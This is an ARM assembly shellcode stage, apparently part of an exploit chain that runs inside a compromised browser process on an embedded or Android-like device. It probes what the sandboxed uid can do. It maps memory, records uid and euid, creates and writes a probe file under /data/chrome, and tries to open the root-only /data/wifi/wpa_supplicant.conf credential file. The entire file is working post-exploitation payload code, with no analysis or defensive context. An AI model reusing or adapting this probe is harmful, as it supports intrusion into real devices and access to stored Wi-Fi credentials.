.arm
.syntax unified
.global _start
@ s6: which file/syscall primitives work at uid=chrome?
@   open("/data/chrome/__s6probe", O_WRONLY|O_CREAT)=5 -> 18
@   if ok: write(fd,"AB",2)=4 -> 1c
@   open("/data/wifi/wpa_supplicant.conf", O_RDONLY)=5 -> 20 (can we read root-wifi file? 0600 wifi)
@   open("/data/chrome", O_RDONLY|O_DIRECTORY)=5 -> 24
@   getuid()=24? on ARM getuid=199 -> 28
@   geteuid()=201 -> 2c
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    @ getuid
    mov r7, #199
    svc #0
    str r0, [r11, #0x28]
    @ geteuid
    mov r7, #201
    svc #0
    str r0, [r11, #0x2c]
    @ open probe path
    adr r0, pathprobe
    mov r1, #0x41      @ O_WRONLY|O_CREAT
    movw r2, #0x1a4    @ 0644
    mov r7, #5
    svc #0
    str r0, [r11, #0x18]
    cmp r0, #0
    blt no_w
    mov r4, r0
    movw r3, #0x4241
    str r3, [r11, #0x50]
    mov r0, r4
    add r1, r11, #0x50
    mov r2, #2
    mov r7, #4
    svc #0
    str r0, [r11, #0x1c]
no_w:
    @ open /data/wifi/wpa_supplicant.conf O_RDONLY
    adr r0, pathwpa
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x20]
    @ open /data/chrome O_RDONLY|O_DIRECTORY(0x10000)
    adr r0, pathdir
    movw r1, #0
    movt r1, #0x1
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x24]
    mov r0, r11
    pop {r4-r11, pc}
pathprobe: .asciz "/data/chrome/__s6probe"
pathwpa:   .asciz "/data/wifi/wpa_supplicant.conf"
pathdir:   .asciz "/data/chrome"
